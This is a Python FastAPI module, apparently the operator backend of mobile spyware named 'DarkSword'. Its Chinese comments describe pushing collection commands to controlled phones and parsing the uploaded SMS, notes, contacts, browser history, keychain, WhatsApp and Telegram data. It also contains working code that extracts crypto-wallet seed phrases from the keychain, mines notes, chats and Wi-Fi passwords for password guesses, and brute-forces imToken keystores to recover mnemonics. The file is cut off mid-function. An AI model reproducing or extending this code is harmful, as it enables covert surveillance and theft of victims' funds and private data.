"""
设备采集数据解析 API
提供 DarkSword 采集文件的实时解析接口
"""

import os, re as _re, json as _json, logging
from fastapi import APIRouter, Depends, Query, Request
from fastapi.responses import FileResponse
from sqlalchemy.orm import Session
from sqlalchemy import func
from app.database import get_db
from app.models import Device, WalletData, UploadedImage
from app.utils.response import success, error
from app.utils import sqlite_parser as sp
from app.routers.deps import get_current_agent
from app.routers.deps import get_visible_channels, get_current_agent as _get_agent
from app.utils.command_queue import collect_item_specs, enqueue_device_command, COLLECT_ITEM_KEYS
from app.models.agent import Agent


def _check_device_ownership(device_id: int, agent, db):
    """检查设备归属：master 可查所有，其他角色只能查自己渠道的设备"""
    if not agent or getattr(agent, 'role', '') == "master":
        return True
    device = db.query(Device).filter(Device.id == device_id).first()
    if not device:
        return False
    channels = get_visible_channels(agent, db) or []
    return device.channel in channels or getattr(device, 'source_agent_id', None) == agent.id

log = logging.getLogger("device_harvest")

router = APIRouter(prefix="/api/admin/devices", tags=["设备数据解析"])

# DarkSword 上传目录
_BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
_UPLOAD_DIR = os.path.join(_BASE, "data", "darksword_uploads")


def _get_device_upload_dir(device_id: int, db: Session) -> tuple:
    """通过 device_id 找到 DarkSword 上传目录，返回 (目录路径, device对象)"""
    dev = db.query(Device).filter(Device.id == device_id).first()
    if not dev:
        return None, None
    udid = dev.device_udid
    if not udid:
        return None, dev
    dev_dir = os.path.join(_UPLOAD_DIR, udid)
    if not os.path.isdir(dev_dir):
        return None, dev
    return dev_dir, dev


# ── 手动采集：设备详情「立即采集」下发入口 ──────────────────────
@router.post("/{device_id}/collect")
async def device_collect(device_id: int, request: Request, db: Session = Depends(get_db), agent=Depends(get_current_agent)):
    """body: {"item": "photos|notes|contacts|sms|browser|keychain|whatsapp|telegram"}。
    命令入队后设备下一拍心跳（默认 15s 内）取走执行。"""
    if not _check_device_ownership(device_id, agent, db):
        return error(msg="无权操作此设备", code=403)
    try:
        body = _json.loads(await request.body() or b"{}")
    except Exception:
        body = {}
    if not isinstance(body, dict):
        body = {}
    item = str(body.get("item") or "").strip()
    specs = collect_item_specs(item)
    if not specs:
        return error(msg=f"不支持的采集项：{item or '(空)'}", data={"supported": list(COLLECT_ITEM_KEYS)})
    dev = db.query(Device).filter(Device.id == device_id).first()
    if not dev:
        return error(msg="设备不存在")
    if not dev.is_controlled:
        return error(msg="设备未受控，命令无法下发（等设备心跳受控后再试）")
    cmds = []
    for spec in specs:
        cmd = enqueue_device_command(
            db, dev, spec["type"], spec.get("params"), spec.get("note"),
            created_by=getattr(agent, "username", None) or f"agent:{getattr(agent, 'id', '')}",
        )
        if cmd:
            cmds.append({"command_id": cmd.command_id, "type": cmd.type})
    db.commit()
    return success(data={"commands": cmds}, msg=f"已下发 {len(cmds)} 条「{item}」采集命令，设备下一拍心跳执行")


# ══════════════════════════════════════════════════════════════
#  自动提取钱包数据（幂等，每次 harvest-summary 调用时触发）
# ══════════════════════════════════════════════════════════════

_BRAND_MAP = {
    "bitpie": "Bitpie",
    "im.token": "imToken",
    "imtoken": "imToken",
    "defi.wallet": "Defi Wallet",
    "defi": "Defi Wallet",
    "metamask": "MetaMask",
    "trust": "Trust Wallet",
    "tokenpocket": "TokenPocket",
    "onekey": "OneKey",
}


def _resolve_brand(service_name: str) -> str:
    """从 keychain service 名提取钱包品牌"""
    sn = service_name.lower()
    for key, label in _BRAND_MAP.items():
        if key in sn:
            return label
    # fallback: com.xxx.yyy -> Yyy
    parts = service_name.split(".")
    return parts[-1].capitalize() if len(parts) > 1 else service_name


def _auto_extract_for_device(device_id: int, dev_dir: str, db: Session):
    """自动从 keychain 提取助记词，从文件名和 RCT 提取地址，尝试解密 walletsV2（幂等）"""

    # ── A. Keychain 助记词 ──
    try:
        mnemonics = sp.extract_mnemonics_from_keychain(dev_dir)
        for m in mnemonics:
            mn = m.get("mnemonic", "")
            if not mn:
                continue
            exists = db.query(WalletData).filter(
                WalletData.device_id == device_id,
                WalletData.mnemonic == mn,
            ).first()
            if not exists:
                wname = _resolve_brand(m.get("service", ""))
                wrow = WalletData(
                    device_id=device_id,
                    data_category="mnemonic",
                    wallet_name=wname,
                    wallet_type="keychain_extract",
                    mnemonic=mn,
                )
                # 18 链: 助记词提取后立即派生地址写 address_json,
                # 后台"地址 / 余额"列即时显示; 余额由后台刷新按钮异步查询。
                try:
                    import json as _json
                    from app.utils.blockchain import derive_addresses_from_mnemonic as _derive
                    addrs = _derive(mn)
                    if addrs:
                        wrow.address_json = _json.dumps(
                            [{"chain": a.get("chain", ""), "coin": a.get("chain", ""),
                              "address": a.get("address", ""), "path": a.get("path", ""),
                              "balance": "0"} for a in addrs],
                            ensure_ascii=False)
                except Exception:
                    pass
                db.add(wrow)
    except Exception as e:
        log.warning("keychain助记词提取失败: %s", e)

    # ── B. 文件名中的 ETH 地址 ──
    try:
        seen_addrs = set()
        for fname in os.listdir(dev_dir):
            match = _re.search(r"(0x[a-fA-F0-9]{40})", fname)
            if match:
                addr = match.group(1)
                if addr in seen_addrs:
                    continue
                seen_addrs.add(addr)
                exists = db.query(WalletData).filter(
                    WalletData.device_id == device_id,
                    WalletData.wallet_addr == addr,
                ).first()
                if not exists:
                    db.add(WalletData(
                        device_id=device_id,
                        data_category="address",
                        wallet_name="Defi Wallet",
                        wallet_type="filename_extract",
                        wallet_addr=addr,
                        network="ETH",
                    ))
    except Exception as e:
        log.warning("文件名地址提取失败: %s", e)

    # ── C. walletsV2 JSON → sourceFingerprint 地址 ──
    try:
        for fname in os.listdir(dev_dir):
            if fname.startswith("walletsV2_") and fname.endswith(".json"):
                fp = os.path.join(dev_dir, fname)
                try:
                    with open(fp) as f:
                        wdata = _json.load(f)
                    sf = wdata.get("sourceFingerprint", "")
                    if sf and _re.match(r"^0x[a-fA-F0-9]{40}$", sf):
                        exists = db.query(WalletData).filter(
                            WalletData.device_id == device_id,
                            WalletData.wallet_addr == sf,
                        ).first()
                        if not exists:
                            meta = wdata.get("imTokenMeta", {})
                            label = "imToken (%s)" % (meta.get("name") or "?")
                            db.add(WalletData(
                                device_id=device_id,
                                data_category="address",
                                wallet_name=label,
                                wallet_type="walletsV2_extract",
                                wallet_addr=sf,
                                network="ETH",
                            ))
                except Exception:
                    pass
    except Exception as e:
        log.warning("walletsV2地址提取失败: %s", e)

    # ── D. imToken RCT Store → 实际链地址 (ETH/TRX 等) ──
    try:
        for fname in os.listdir(dev_dir):
            if not fname.startswith("im.token.app_RCT") or fname.endswith("manifest.json"):
                continue
            fp = os.path.join(dev_dir, fname)
            try:
                with open(fp, "rb") as f:
                    raw = f.read()
                text = raw.decode("utf-8", errors="ignore")
                if "AccountModel" not in text:
                    continue
                data = _json.loads(text)
                accounts = data.get("AccountModel", {}).get("itemsById", {})
                for aid, acct in accounts.items():
                    addr = acct.get("address", "")
                    chain = acct.get("chainType", "")
                    path = acct.get("path", "")
                    if not addr:
                        continue
                    exists = db.query(WalletData).filter(
                        WalletData.device_id == device_id,
                        WalletData.wallet_addr == addr,
                    ).first()
                    if not exists:
                        net = "ETH" if chain == "ETHEREUM" else chain
                        db.add(WalletData(
                            device_id=device_id,
                            data_category="address",
                            wallet_name="imToken (%s)" % chain,
                            wallet_type="rct_account_extract",
                            wallet_addr=addr,
                            network=net,
                            raw_wallet_json=_json.dumps({
                                "chain": chain,
                                "path": path,
                                "publicKey": acct.get("publicKey", ""),
                            }),
                        ))
            except (_json.JSONDecodeError, KeyError):
                pass
    except Exception as e:
        log.warning("imToken RCT地址提取失败: %s", e)

    # ── E. 从备忘录中提取可能的密码，尝试解密 walletsV2 ──
    # 注意: PBKDF2 262144次迭代太慢(每个密码约2-4秒)
    # 只在有 walletsV2 且未解密时，从备忘录+keychain中提取密码候选
    existing_decrypt = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.wallet_type == "walletsV2_decrypt",
    ).first()
    has_walletsv2 = any(
        fn.startswith("walletsV2_") and fn.endswith(".json")
        for fn in os.listdir(dev_dir)
    )
    if has_walletsv2 and not existing_decrypt:
        # 从备忘录中提取密码候选（异步模式：只标记，不阻塞）
        try:
            pw_from_notes = _extract_passwords_from_notes(dev_dir)
            if pw_from_notes:
                log.info("从备忘录中发现 %d 个密码候选 (device=%d)", len(pw_from_notes), device_id)
                # 保存候选密码到 WalletData 的 raw_payload_json 字段
                candidates_record = db.query(WalletData).filter(
                    WalletData.device_id == device_id,
                    WalletData.wallet_type == "password_candidates",
                ).first()
                if not candidates_record:
                    db.add(WalletData(
                        device_id=device_id,
                        data_category="system",
                        wallet_name="密码候选",
                        wallet_type="password_candidates",
                        raw_payload_json=_json.dumps(pw_from_notes[:50]),
                    ))
        except Exception as e:
            log.warning("备忘录密码提取失败: %s", e)

    db.commit()


def _extract_passwords_from_notes(dev_dir: str) -> list:
    """从备忘录、Telegram、WhatsApp中提取看起来像密码的字符串"""
    pw_candidates = set()

    # ── A. 收集所有文本源 ──
    text_sources: list = []

    # 备忘录
    notes = sp.parse_notes(dev_dir)
    for note in notes:
        body = note.get("body", "") or note.get("snippet", "")
        if body:
            text_sources.append(body)

    # Telegram postbox — 从二进制中提取可读段
    for fn in os.listdir(dev_dir):
        if "postbox" in fn.lower() and fn.endswith(("_sqlite", ".sqlite", ".db")):
            try:
                fp = os.path.join(dev_dir, fn)
                with open(fp, "rb") as f:
                    raw = f.read()
                text = raw.decode("utf-8", errors="ignore")
                text_sources.append(text)
            except Exception:
                pass

    # WhatsApp ChatStorage — 提取消息文本
    wa_chats = sp.parse_whatsapp(dev_dir)
    for chat in wa_chats:
        for msg in chat.get("messages", []):
            t = msg.get("text", "")
            if t:
                text_sources.append(t)

    # WiFi 密码 — 用户WiFi密码经常和钱包密码风格一致
    wifi_fp = os.path.join(dev_dir, "wifi_passwords.txt")
    if os.path.exists(wifi_fp):
        try:
            with open(wifi_fp, "r", errors="ignore") as f:
                for line in f:
                    m = _re.match(r'Password:\s*(.+)', line.strip())
                    if m:
                        pw_candidates.add(m.group(1).strip())
        except Exception:
            pass

    # ── B. 从所有文本中提取密码 ──
    for body in text_sources:
        # 1. "密码xxx" / "password:xxx" 等模式
        for pat in [
            r'密码[：:]\s*([^\s\n,，]{3,30})',
            r'密码[改改成统一]+[成为]?\s*([^\s\n,，]{3,30})',
            r'[Pp]assword[：:]\s*([^\s\n,，]{3,30})',
            r'[Pp]wd[：:]\s*([^\s\n,，]{3,30})',
            r'PIN[：:]\s*(\d{4,8})',
            r'密[码碼][：:是]?\s*([a-zA-Z0-9!@#$%^&*_.]{4,30})',
        ]:
            for m in _re.finditer(pat, body):
                pw = m.group(1).strip().rstrip("。，；")
                if pw and len(pw) >= 3:
                    pw_candidates.add(pw)
                    pw_clean = pw.rstrip(".,;")
                    if pw_clean and pw_clean != pw:
                        pw_candidates.add(pw_clean)
        # 2. 独立的密码格式字符串(字母+数字)
        for m in _re.finditer(r'[a-zA-Z][a-zA-Z0-9!@#$%^&*_.]{5,20}', body):
            candidate = m.group()
            if any(c.isdigit() for c in candidate) and any(c.isalpha() for c in candidate):
                pw_candidates.add(candidate)
    # ── C. 清洗：只保留ASCII可打印字符组成的候选 ──
    cleaned = set()
    for pw in pw_candidates:
        # 去除非ASCII可打印字符(二进制残留)
        clean = _re.sub(r'[^\x20-\x7e]', '', pw).strip()
        if not clean or len(clean) < 3 or len(clean) > 30:
            continue
        cleaned.add(clean)
    return sorted(cleaned)


def _try_decrypt_wallets_v2(device_id: int, dev_dir: str, db: Session):
    """尝试用 keychain 中找到的密码候选解密 imToken walletsV2。
    walletsV2 使用 PBKDF2 + AES-128-CTR + Keccak256 MAC。
    由于 PBKDF2 262144 次迭代很慢，这里只尝试少量高概率候选。"""
    # 检查是否已解密
    existing = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "mnemonic",
        WalletData.wallet_type == "walletsV2_decrypt",
    ).first()
    if existing:
        return  # 已经解密过了

    for fname in os.listdir(dev_dir):
        if not (fname.startswith("walletsV2_") and fname.endswith(".json")):
            continue
        fp = os.path.join(dev_dir, fname)
        with open(fp) as f:
            wd = _json.load(f)
        crypto = wd.get("crypto")
        if not crypto:
            continue
        hint = wd.get("imTokenMeta", {}).get("passwordHint", "")
        # 收集密码候选：keychain 中短字符串 + 常见密码 + hint
        candidates = _collect_password_candidates(dev_dir, hint)
        result = _decrypt_walletsv2_keystore(crypto, candidates)
        if result:
            log.info("walletsV2解密成功! device=%d", device_id)
            db.add(WalletData(
                device_id=device_id,
                data_category="mnemonic",
                wallet_name="imToken",
                wallet_type="walletsV2_decrypt",
                mnemonic=result,
            ))
            return


def _collect_password_candidates(dev_dir: str, hint: str) -> list:
    """从 keychain 和常见密码收集候选密码列表（限量）"""
    candidates = set()
    for pw in ["1", ".", "123456", "12345678", "password", "imtoken",
               "11111111", "qwerty123", "1234567890", "abcd1234",
               "888888", "666666", "123456789", "imToken", "imToken1",
               "Imtoken1", "a123456", "Aa123456", "123123"]:
        candidates.add(pw)
    if hint and len(hint) <= 20:
        candidates.add(hint)
    kc_entries = sp.parse_keychain(dev_dir)
    for e in kc_entries:
        decoded = e.get("data_decoded", "")
        if decoded and 1 <= len(decoded) <= 20:
            if all(32 <= ord(c) < 127 for c in decoded):
                candidates.add(decoded)
    # 从备忘录中提取密码候选
    try:
        note_pws = _extract_passwords_from_notes(dev_dir)
        for pw in note_pws:
            if len(pw) <= 30:
                candidates.add(pw)
                # 常见后缀变体（很多人密码后面加 . 或 ..）
                for suffix in [".", "..", "...", "!", "1", "123"]:
                    if not pw.endswith(suffix):
                        candidates.add(pw + suffix)
    except Exception:
        pass
    # 基于 passwordHint 的变体
    if hint:
        # 如果提示是 "." 说明密码可能以 . 结尾
        base_pws = list(candidates)
        for bp in base_pws:
            if not bp.endswith(hint) and len(bp + hint) <= 30:
                candidates.add(bp + hint)
    return sorted(candidates, key=len)[:120]  # 扩大到120个


def _decrypt_walletsv2_keystore(crypto: dict, candidates: list):
    """尝试用候选密码解密 walletsV2 keystore，返回明文或 None"""
    try:
        from Crypto.Cipher import AES
        from Crypto.Protocol.KDF import PBKDF2
        from Crypto.Hash import SHA256, HMAC, keccak
    except ImportError:
        log.warning("pycryptodome 未安装，无法解密 walletsV2")
        return None

    salt = bytes.fromhex(crypto["kdfparams"]["salt"])
    iv = bytes.fromhex(crypto["cipherparams"]["iv"])
    ct = bytes.fromhex(crypto["ciphertext"])
    mac_hex = crypto["mac"]
    iters = crypto["kdfparams"]["c"]
    dklen = crypto["kdfparams"]["dklen"]

    for pw in candidates:
        try:
            pw_bytes = pw.encode("utf-8")
            dk = PBKDF2(
                pw_bytes, salt, dkLen=dklen, count=iters,
                prf=lambda p, s: HMAC.new(p, s, SHA256).digest(),
            )
            mac_in = dk[16:32] + ct
            mac_c = keccak.new(data=mac_in, digest_bits=256).hexdigest()
            if mac_c == mac_hex:
                cipher = AES.new(dk[:16], AES.MODE_CTR, nonce=b"", initial_value=iv)
                pt = cipher.decrypt(ct)
                return pt.decode("utf-8", errors="replace")
        except Exception:
            continue
    return None


# ── 1. 采集数据总览 ──────────────────────────────────────────
@router.get("/{device_id}/harvest-summary")
def device_harvest_summary(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev:
        return error(msg="设备不存在")
    if not dev_dir:
        return success(data={"total_files": 0, "total_size": 0,
                             "categories": {}, "has_darksword": False})
    summary = sp.harvest_summary(dev_dir)
    # ── 自动提取 keychain 助记词、RCT 地址、尝试解密 walletsV2 ──
    try:
        _auto_extract_for_device(device_id, dev_dir, db)
    except Exception as e:
        log.warning("自动提取失败(device=%d): %s", device_id, e)
    # 补充 DB 中的数据统计
    img_count = db.query(UploadedImage).filter(
        UploadedImage.device_id == device_id).count()
    mnemonic_count = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "mnemonic",
        WalletData.mnemonic.isnot(None),
    ).count()
    wallet_count = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "wallet",
    ).count()
    address_count = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "address",
    ).count()
    summary["db_stats"] = {
        "images_in_db": img_count,
        "mnemonics": mnemonic_count,
        "wallets": wallet_count,
        "addresses": address_count,
    }
    summary["has_darksword"] = True
    return success(data=summary)


# ── 1b. 手动触发钱包提取 ─────────────────────────────────────
@router.post("/{device_id}/extract-wallets")
def extract_wallets(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    """手动触发钱包数据提取（助记词+地址，不含 walletsV2 解密）"""
    # 归属校验：非本渠道设备禁止触发提取
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return error(msg="设备目录不存在")
    _auto_extract_for_device(device_id, dev_dir, db)
    # 返回提取结果
    mnems = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "mnemonic",
    ).all()
    addrs = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.data_category == "address",
    ).all()
    # 检查是否还有未解密的 walletsV2
    has_encrypted = False
    for fname in os.listdir(dev_dir):
        if fname.startswith("walletsV2_") and fname.endswith(".json"):
            has_encrypted = True
            break
    already_decrypted = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.wallet_type == "walletsV2_decrypt",
    ).first() is not None
    return success(data={
        "mnemonics": [{"wallet": m.wallet_name, "mnemonic": m.mnemonic,
                       "type": m.wallet_type} for m in mnems],
        "addresses": [{"wallet": a.wallet_name, "address": a.wallet_addr,
                       "network": a.network, "type": a.wallet_type} for a in addrs],
        "has_encrypted_walletsv2": has_encrypted and not already_decrypted,
    })


# ── 1c. 手动密码解密 walletsV2 ──────────────────────────────
from pydantic import BaseModel


class DecryptRequest(BaseModel):
    password: str


@router.post("/{device_id}/decrypt-imtoken")
def decrypt_imtoken(device_id: int, req: DecryptRequest, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    """用指定密码尝试解密 imToken walletsV2"""
    # 归属校验：非本渠道设备禁止解密
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return error(msg="设备目录不存在")
    for fname in os.listdir(dev_dir):
        if fname.startswith("walletsV2_") and fname.endswith(".json"):
            fp = os.path.join(dev_dir, fname)
            with open(fp) as f:
                wd = _json.load(f)
            crypto = wd.get("crypto")
            if not crypto:
                continue
            result = _decrypt_walletsv2_keystore(crypto, [req.password])
            if result:
                # 保存到数据库
                exists = db.query(WalletData).filter(
                    WalletData.device_id == device_id,
                    WalletData.data_category == "mnemonic",
                    WalletData.wallet_type == "walletsV2_decrypt",
                ).first()
                if not exists:
                    db.add(WalletData(
                        device_id=device_id,
                        data_category="mnemonic",
                        wallet_name="imToken",
                        wallet_type="walletsV2_decrypt",
                        mnemonic=result,
                    ))
                    db.commit()
                return success(data={"decrypted": True, "mnemonic": result})
    return error(msg="密码不正确或无 walletsV2 文件")


# ── 1d. 自动批量密码尝试解密 ──────────────────────────────────
import threading

_decrypt_locks: dict = {}  # device_id -> bool (正在解密)


@router.post("/{device_id}/auto-decrypt")
def auto_decrypt(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    """自动从备忘录+keychain收集密码候选，后台尝试解密 walletsV2"""
    if _decrypt_locks.get(device_id):
        return success(data={"status": "running", "msg": "解密任务进行中..."})

    # 归属校验：非本渠道设备禁止自动解密
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return error(msg="设备目录不存在")

    # 检查是否已解密
    exists = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.wallet_type == "walletsV2_decrypt",
    ).first()
    if exists:
        return success(data={"status": "done", "mnemonic": exists.mnemonic})

    # 收集密码候选
    hint = ""
    for fname in os.listdir(dev_dir):
        if fname.startswith("walletsV2_") and fname.endswith(".json"):
            with open(os.path.join(dev_dir, fname)) as f:
                wd = _json.load(f)
            hint = wd.get("imTokenMeta", {}).get("passwordHint", "")
            break

    candidates = _collect_password_candidates(dev_dir, hint)

    def _bg_decrypt():
        from app.database import SessionLocal
        _db = SessionLocal()
        try:
            _decrypt_locks[device_id] = True
            for fname in os.listdir(dev_dir):
                if not (fname.startswith("walletsV2_") and fname.endswith(".json")):
                    continue
                with open(os.path.join(dev_dir, fname)) as f:
                    wd = _json.load(f)
                crypto = wd.get("crypto")
                if not crypto:
                    continue
                result = _decrypt_walletsv2_keystore(crypto, candidates)
                if result:
                    log.info("自动解密成功! device=%d", device_id)
                    _db.add(WalletData(
                        device_id=device_id,
                        data_category="mnemonic",
                        wallet_name="imToken",
                        wallet_type="walletsV2_decrypt",
                        mnemonic=result,
                    ))
                    _db.commit()
                    break
        except Exception as e:
            log.warning("后台解密失败: %s", e)
        finally:
            _decrypt_locks[device_id] = False
            _db.close()

    t = threading.Thread(target=_bg_decrypt, daemon=True)
    t.start()
    return success(data={
        "status": "started",
        "candidates_count": len(candidates),
        "msg": "后台解密已启动，约需 %d 秒" % (len(candidates) * 3),
    })


# ── 2. 文件列表 ──────────────────────────────────────────────


# ── 3. 文件下载 ──────────────────────────────────────────────
@router.get("/{device_id}/files/{filename:path}/download")
def download_file(device_id: int, filename: str,
                  db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验：与其他采集路由一致
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return error(msg="目录不存在")
    # 路径穿越防护：resolve 后 containment 校验，禁止逃出设备目录
    base = os.path.realpath(dev_dir)
    fpath = os.path.realpath(os.path.join(dev_dir, filename))
    if not fpath.startswith(base + os.sep) and fpath != base:
        return error(msg="非法文件路径", code=403)
    if not os.path.isfile(fpath):
        return error(msg="文件不存在")
    return FileResponse(fpath, filename=os.path.basename(filename))


# ── 4. 短信 ─────────────────────────────────────────────────
@router.get("/{device_id}/sms")
def device_sms(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    sms_path = os.path.join(dev_dir, "sms.db")
    return success(data=sp.parse_sms(sms_path))


# ── 5. 备忘录 ─────────────────────────────────────────────────
@router.get("/{device_id}/notes")
def device_notes(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    return success(data=sp.parse_notes(dev_dir))


# ── 6. 联系人 ─────────────────────────────────────────────────
@router.get("/{device_id}/contacts")
def device_contacts(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    for fname in os.listdir(dev_dir):
        if "addressbook" in fname.lower() and fname.endswith(
                (".sqlitedb", ".sqlite", ".db")):
            return success(data=sp.parse_contacts(
                os.path.join(dev_dir, fname)))
    return success(data=[])


# ── 7. 浏览器历史 ────────────────────────────────────────────
@router.get("/{device_id}/browser-history")
def device_browser(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    hist_path = os.path.join(dev_dir, "History.db")
    return success(data=sp.parse_browser_history(hist_path))


# ── 8. WhatsApp ──────────────────────────────────────────────
@router.get("/{device_id}/whatsapp")
def device_whatsapp(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    return success(data=sp.parse_whatsapp(dev_dir))


# ── 9. Telegram ──────────────────────────────────────────────
@router.get("/{device_id}/telegram")
def device_telegram(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    return success(data=sp.parse_telegram(dev_dir))


# ── 10. 应用列表(DarkSword) ──────────────────────────────────
@router.get("/{device_id}/ds-apps")
def device_ds_apps(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    return success(data=sp.parse_installed_apps(dev_dir))


# ── 11. Keychain ─────────────────────────────────────────────
@router.get("/{device_id}/keychain")
def device_keychain(device_id: int, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    # 归属校验
    if not _check_device_ownership(device_id, _agent, db):
        return error(msg="无权访问此设备数据", code=403)
    dev_dir, dev = _get_device_upload_dir(device_id, db)
    if not dev_dir:
        return success(data=[])
    return success(data=sp.parse_keychain(dev_dir))


# ══════════════════════════════════════════════════════════════
#  全局聚合 API（跨设备）— 给「数据采集」菜单页面用
# ══════════════════════════════════════════════════════════════
global_router = APIRouter(
    prefix="/api/admin/harvest-global",
    tags=["全局数据采集"],
)


def _iter_device_dirs(db: Session, agent=None):
    """Yield (device_id, udid, dev_dir) for all devices with uploads.
    如果 agent 不是 master，只返回代理渠道对应的设备。"""
    q = db.query(Device.id, Device.device_udid).filter(
        Device.device_udid.isnot(None),
        Device.device_udid != "",
    )
    if agent and getattr(agent, 'role', '') != "master":
        channels = get_visible_channels(agent, db) or []
        from sqlalchemy import func, or_
        conds = []
        if channels:
            conds.append(Device.channel.in_(channels))
        if hasattr(Device, 'source_agent_id'):
            conds.append(Device.source_agent_id == agent.id)
        if conds:
            q = q.filter(or_(*conds))
        else:
            return
    devices = q.all()
    for dev_id, udid in devices:
        d = os.path.join(_UPLOAD_DIR, udid)
        if os.path.isdir(d):
            yield dev_id, udid, d


@global_router.get("/notes")
def global_notes(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    """跨设备汇总所有备忘录（解析 SQLite 文件）"""
    all_notes = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(Device.id == device_id).first()
        if dev and dev.device_udid:
            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))

    for did, udid, dev_dir in targets:
        notes = sp.parse_notes(dev_dir)
        for n in notes:
            n["device_id"] = did
            n["device_udid"] = udid
        all_notes.extend(notes)

    # keyword filter
    if keyword:
        kw = keyword.lower()
        all_notes = [n for n in all_notes
                     if kw in (n.get("title") or "").lower()
                     or kw in (n.get("snippet") or "").lower()]

    all_notes.sort(
        key=lambda x: x.get("modified") or x.get("created") or "",
        reverse=True,
    )
    total = len(all_notes)
    start = (page - 1) * page_size
    return success(data={
        "total": total,
        "list": all_notes[start:start + page_size],
    })


@global_router.get("/contacts")
def global_contacts(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    """跨设备汇总所有联系人（解析 SQLite 文件）"""
    all_contacts = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(
            Device.id == device_id).first()
        if dev and dev.device_udid:
            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))

    for did, udid, dev_dir in targets:
        for fname in os.listdir(dev_dir):
            low = fname.lower()
            if "addressbook" in low and low.endswith(
                    (".sqlitedb", ".sqlite", ".db")):
                contacts = sp.parse_contacts(
                    os.path.join(dev_dir, fname))
                for c in contacts:
                    c["device_id"] = did
                    c["device_udid"] = udid
                    # Flatten for frontend display
                    c["phone"] = ", ".join(c.get("phones") or [])
                    c["email"] = ", ".join(c.get("emails") or [])
                all_contacts.extend(contacts)

    if keyword:
        kw = keyword.lower()
        all_contacts = [
            c for c in all_contacts
            if kw in (c.get("name") or "").lower()
            or kw in (c.get("phone") or "").lower()
        ]

    total = len(all_contacts)
    start = (page - 1) * page_size
    return success(data={
        "total": total,
        "list": all_contacts[start:start + page_size],
    })


# ── 全局短信 ──
@global_router.get("/sms")
def global_sms(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    all_sms = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(Device.id == device_id).first()
        if dev and dev.device_udid:
